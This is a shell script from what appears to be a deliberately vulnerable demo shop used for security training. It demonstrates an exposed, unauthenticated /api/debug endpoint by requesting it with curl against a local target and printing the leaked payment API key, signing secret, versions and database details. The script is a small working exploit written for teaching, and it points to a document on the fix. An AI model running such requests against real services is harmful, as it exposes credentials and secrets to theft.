#!/bin/sh
# Scenario 05 - A02 Security Misconfiguration: exposed debug endpoint.
#
# GET /api/debug is an internal diagnostics endpoint left on the public API with
# no authentication. A single unauthenticated request leaks environment secrets,
# framework versions, the full app config and the database contents.
# Targets only this demo shop.
#
# Usage: scenarios/05_security_misconfiguration.sh [base-url]
#        base-url defaults to http://127.0.0.1:8080
set -eu

BASE="${1:-http://127.0.0.1:8080}"

echo "Target: $BASE"
echo "Requesting $BASE/api/debug with no authentication at all:"
echo
curl -fsS "$BASE/api/debug" | python3 -I -c '
import json, sys
d = json.load(sys.stdin)
env = d["environment"]
print("  service        :", d["service"], "(debug =", d["debug"], ")")
print("  flask version  :", d["versions"]["flask"])
print("  python         :", d["versions"]["python"].split()[0])
print("  PAYMENT_API_KEY:", env.get("PAYMENT_API_KEY"))
print("  SIGNING_SECRET :", env.get("INTERNAL_SIGNING_SECRET"))
print("  TRUSTED_WAF    :", repr(env.get("TRUSTED_WAF_ADDRS", "")))
print("  database path  :", d["database"]["path"])
print("  table row counts:")
for name, count in d["database"]["tables"].items():
    print("    %-16s %d" % (name, count))
'
echo
echo "Done. See docs/scenarios/05-security-misconfiguration.en.md for how this would be fixed."
